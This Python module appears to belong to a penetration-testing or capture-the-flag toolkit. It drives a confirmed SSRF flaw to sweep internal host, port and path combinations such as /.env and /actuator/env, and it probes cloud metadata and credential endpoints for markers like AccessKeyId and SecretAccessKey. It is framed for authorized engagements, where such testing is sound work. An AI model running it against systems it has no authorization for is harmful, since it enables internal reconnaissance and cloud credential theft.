"""SSRF chain enumerator — turn a confirmed SSRF primitive into internal reach.

Omnitrix's ssrf hunter stops at reachability proof (the §4c ceiling). On an
AUTHORIZED engagement where deeper confirmation is in scope (a lab, or written
authorization), this helper drives a confirmed SSRF primitive to enumerate
internal services and read SHORT sensitive responses (flags, config), scanning
each for flag patterns and cloud-metadata markers.

You pass a `fetch(url) -> text` callable that performs the SSRF (e.g. the avatar
field). The enumerator never opens its own socket — it only drives the primitive
you already proved — and it reads, it does not extract credentials in bulk.
"""
from __future__ import annotations

from dataclasses import dataclass, field

# Common internal targets worth probing through an SSRF primitive.
INTERNAL_HOSTS = ("127.0.0.1", "localhost", "[::1]")
COMMON_PORTS = (80, 8080, 8000, 3000, 5000, 9000)
COMMON_PATHS = ("/", "/flag", "/flags", "/admin", "/internal", "/debug",
                "/metrics", "/status", "/health", "/config", "/.env",
                "/actuator/env", "/api", "/secret", "/secrets")
CLOUD_TARGETS = (
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.170.2/v2/metadata",
    "http://169.254.170.2/v2/credentials",
    "http://metadata.google.internal/computeMetadata/v1/",
)
_CLOUD_MARKERS = ("ami-id", "AccessKeyId", "SecretAccessKey", "Token",
                  "instance-id", "computeMetadata", "TaskARN")


@dataclass
class SSRFChainResult:
    flags: list = field(default_factory=list)
    hits: list = field(default_factory=list)       # {url, marker/flag, snippet}
    cloud: list = field(default_factory=list)
    notes: list = field(default_factory=list)


def _scan(text: str, flag_platform=None) -> list[str]:
    from ctf.flag import extract_flags
    return extract_flags(text or "", flag_platform)


def enumerate_internal(fetch, hosts=INTERNAL_HOSTS, ports=COMMON_PORTS,
                       paths=COMMON_PATHS, flag_platform=None,
                       max_requests: int = 200) -> SSRFChainResult:
    """Drive the SSRF primitive across internal host:port/path; collect flags."""
    result = SSRFChainResult()
    seen_flags: set[str] = set()
    n = 0
    for host in hosts:
        for port in ports:
            for path in paths:
                if n >= max_requests:
                    result.notes.append("request cap reached")
                    return result
                n += 1
                url = f"http://{host}:{port}{path}"
                try:
                    body = fetch(url) or ""
                except Exception:
                    continue
                for f in _scan(body, flag_platform):
                    if f not in seen_flags:
                        seen_flags.add(f)
                        result.flags.append(f)
                        result.hits.append({"url": url, "flag": f})
                if body.strip() and not _scan(body, flag_platform):
                    # a non-empty internal response worth a human look
                    result.hits.append({"url": url, "snippet": body[:120]})
    return result


def probe_cloud_metadata(fetch, targets=CLOUD_TARGETS, flag_platform=None) -> SSRFChainResult:
    """Reachability + short-read of cloud metadata endpoints (proof, not creds)."""
    result = SSRFChainResult()
    for url in targets:
        try:
            body = fetch(url) or ""
        except Exception:
            continue
        for f in _scan(body, flag_platform):
            if f not in result.flags:
                result.flags.append(f)
        marker = next((m for m in _CLOUD_MARKERS if m in body), None)
        if marker:
            result.cloud.append({"url": url, "marker": marker, "snippet": body[:120]})
    if result.cloud:
        result.notes.append("cloud metadata reachable — STOP at proof; do not pull "
                            "credentials in bulk (proof ceiling).")
    return result
